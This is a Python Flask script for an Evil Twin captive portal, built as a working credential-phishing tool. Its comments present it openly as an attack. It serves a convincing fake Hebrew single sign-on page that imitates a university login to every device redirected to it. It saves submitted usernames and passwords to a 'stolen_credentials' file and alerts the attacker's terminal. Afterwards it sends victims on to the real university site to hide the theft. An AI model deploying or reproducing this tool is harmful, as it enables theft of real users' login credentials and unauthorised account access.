from flask import Flask, request, render_template_string, send_file
import time
import os

# Flask is a lightweight Python web framework.
# We use it here to run a mini HTTP server that acts as the captive portal —
# it listens on port 80 and serves fake login pages to any device connected to the Evil Twin.
app = Flask(__name__)

# ---------------------------------------------------------------------------
# Captive portal HTML page
#
# This is the fake login page shown to the victim.
# It mimics a real university SSO login with a two-step flow (email → password),
# which makes it look more convincing and reduces suspicion.
#
# The form POSTs to /login where Flask captures the submitted credentials.
# Both steps are rendered in the DOM at all times; JavaScript toggles their
# visibility with CSS transitions so there is no page reload between steps.
# ---------------------------------------------------------------------------

HTML_PAGE = """
<!DOCTYPE html>
<html lang="he" dir="rtl">

<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>כניסה</title>

<style>

/* Prevent overflow sizing issues */
* {
    box-sizing: border-box;
}

/* Full-screen dark background */
body {
    margin: 0;
    font-family: Arial, sans-serif;
    background: linear-gradient(135deg, #1f1f1f, #2a2a2a);
    color: #e8eaed;
    min-height: 100vh;
    display: flex;
    justify-content: center;
    align-items: center;
    padding: 20px;
}

/* Main container */
.container {
    background: #0b0b0b;
    width: 900px;
    max-width: 100%;
    border-radius: 20px;
    padding: 40px;
    display: flex;
    justify-content: space-between;
    gap: 40px;
    box-shadow: 0 10px 40px rgba(0,0,0,0.6);
}

/* Logo */
.logo {
    width: 90px;
    margin-bottom: 20px;
}

/* Branding panel */
.right {
    width: 40%;
}

.right h1 {
    font-size: 36px;
    margin-bottom: 10px;
}

.right p {
    color: #9aa0a6;
}

/* Form panel */
.left {
    width: 55%;
    position: relative;
    overflow: hidden;
    min-height: 280px;
}

/* Steps */
.step {
    position: absolute;
    width: 100%;
    transition: 0.4s;
}

.step.hidden {
    opacity: 0;
    transform: translateX(-50px);
    pointer-events: none;
}

.step.active {
    opacity: 1;
    transform: translateX(0);
}

/* Inputs */
input {
    width: 100%;
    padding: 16px;
    font-size: 16px;
    border-radius: 8px;
    border: 1px solid #5f6368;
    background: transparent;
    color: white;
    outline: none;
    margin-top: 20px;
    box-sizing: border-box;
}

input:focus {
    border-color: #8ab4f8;
}

/* Links */
.link {
    margin-top: 10px;
    display: block;
    color: #8ab4f8;
    font-size: 14px;
    text-decoration: none;
}

/* Actions row */
.actions {
    margin-top: 30px;
    display: flex;
    justify-content: space-between;
    align-items: center;
}

/* Buttons */
button {
    background: #8ab4f8;
    color: #202124;
    border: none;
    padding: 12px 26px;
    border-radius: 20px;
    cursor: pointer;
    transition: 0.2s;
}

button:hover {
    background: #a6c8ff;
}

/* Back button */
.back {
    background: transparent;
    color: #8ab4f8;
}

/* Responsive layout */
@media (max-width: 768px) {

    .container {
        flex-direction: column;
        padding: 25px;
        gap: 20px;
    }

    .right,
    .left {
        width: 100%;
    }

    .right {
        text-align: center;
    }

    .right h1 {
        font-size: 28px;
    }

    .left {
        min-height: 320px;
    }

    .actions {
        gap: 10px;
    }

    button {
        min-width: 100px;
    }
}

</style>
</head>

<body>

<div class="container">

    <!-- Branding side -->
    <div class="right">
        <img src="logo.png" class="logo" alt="logo">
        <h1 id="title">כניסה</h1>
        <p id="subtitle">המשך לחשבון שלך</p>
    </div>

    <!-- Form side -->
    <div class="left">

        <form method="POST" action="/login">

            <!-- Step 1 -->
            <div class="step active" id="step1">

                <label>כתובת אימייל או טלפון</label>

                <input
                    type="text"
                    id="username-input"
                    name="username"
                    autocomplete="username"
                >

                <a href="#" class="link">שכחת את האימייל?</a>

                <div class="actions">
                    <span></span>

                    <button type="button" onclick="nextStep()">
                        הבא
                    </button>
                </div>

            </div>

            <!-- Step 2 -->
            <div class="step hidden" id="step2">

                <label id="username-label"></label>

                <input
                    type="password"
                    name="password"
                    placeholder="הכנס סיסמה"
                    autocomplete="current-password"
                >

                <a href="#" class="link">שכחת סיסמה?</a>

                <div class="actions">

                    <button
                        type="button"
                        class="back"
                        onclick="prevStep()"
                    >
                        חזרה
                    </button>

                    <button type="submit">
                        התחבר
                    </button>

                </div>

            </div>

        </form>

    </div>

</div>

<script>

/* Move to password step */
function nextStep() {

    const username =
        document.getElementById("username-input").value.trim();

    if (!username) {
        alert("הכנס אימייל");
        return;
    }

    document.getElementById("username-label").innerText = username;

    document.getElementById("step1")
        .classList.replace("active", "hidden");

    document.getElementById("step2")
        .classList.replace("hidden", "active");

    document.getElementById("subtitle").innerText =
        "ברוך הבא";
}

/* Return to username step */
function prevStep() {

    document.getElementById("step2")
        .classList.replace("active", "hidden");

    document.getElementById("step1")
        .classList.replace("hidden", "active");

    document.getElementById("subtitle").innerText =
        "המשך לחשבון שלך";
}

</script>

</body>
</html>
"""

# ---------------------------------------------------------------------------
# Routes
# ---------------------------------------------------------------------------

@app.route('/logo.png')
def serve_logo():
    """Serve the logo image file.

    This route must be defined BEFORE catch_all — otherwise catch_all would
    intercept the GET /logo.png request and return the HTML page instead of the image.
    We resolve the path relative to this script file so it works regardless of
    which directory the script is launched from.
    """
    logo_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'logo.png')
    return send_file(logo_path, mimetype='image/png')

@app.route('/', defaults={'path': ''}, methods=['GET'])
@app.route('/<path:path>', methods=['GET'])
def catch_all(**_):
    """Intercept every HTTP GET request and return the fake login page.

    This is the core of the captive portal mechanism.
    dnsmasq is configured to resolve ALL DNS queries to 192.168.1.1 (our IP),
    so no matter what URL the victim tries to visit, the browser reaches this server.
    This route then serves the phishing page for every URL it receives.
    """
    return render_template_string(HTML_PAGE)

@app.route('/login', methods=['POST'])
def login():
    """Receive the submitted credentials and store them.

    When the victim clicks 'התחבר', the browser POSTs the form here.
    Flask extracts the username and password from the request body,
    writes them to stolen_credentials.txt with a timestamp,
    and prints a real-time alert to the attacker's terminal.

    The victim then sees a convincing loading spinner that redirects
    to the real university site after 3 seconds — reducing suspicion.
    """
    username = request.form.get('username')
    password = request.form.get('password')

    # Write captured credentials to file
    with open("stolen_credentials.txt", "a") as f:
        f.write(f"[{time.ctime()}] User: {username} | Pass: {password}\n")

    # Real-time alert in the attacker's terminal (also picked up by monitor_credentials in evil_twin.py)
    print(f"\n[!!!] Bingo! Captured: {username} / {password}")

    # Show a loading spinner, then redirect to the real site so the victim thinks login succeeded
    return """<!DOCTYPE html>
<html lang="he" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>מתחבר...</title>
<style>
body {
    margin: 0;
    font-family: Arial, sans-serif;
    background: #202124;
    color: #e8eaed;
    display: flex;
    justify-content: center;
    align-items: center;
    height: 100vh;
}
.box { text-align: center; }
.logo { width: 80px; margin-bottom: 30px; }
/* CSS-only spinning animation — no JavaScript needed for the visual effect */
.spinner {
    width: 40px;
    height: 40px;
    border: 4px solid #3c4043;
    border-top: 4px solid #8ab4f8;
    border-radius: 50%;
    animation: spin 1s linear infinite;
    margin: 0 auto 20px;
}
@keyframes spin { 100% { transform: rotate(360deg); } }
h2 { font-size: 18px; font-weight: normal; }
</style>
</head>
<body>
<div class="box">
    <img src="logo.png" class="logo" alt="logo">
    <div class="spinner"></div>
    <h2>מתחבר... אנא המתן</h2>
</div>
<script>
/* After 3 seconds redirect to the real university site.
   The victim assumes login succeeded and they are now online. */
setTimeout(function(){ window.location.href = 'https://www.ariel.ac.il'; }, 3000);
</script>
</body>
</html>"""

# ---------------------------------------------------------------------------
# Entry point
#
# Runs on 0.0.0.0:80 so the server listens on all interfaces.
# Port 80 is the default HTTP port — the victim's device connects here
# automatically when the browser tries to load any HTTP page.
# Requires root (sudo) to bind to port 80.
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    print("[*] Starting captive portal on port 80...")
    app.run(host="0.0.0.0", port=80)
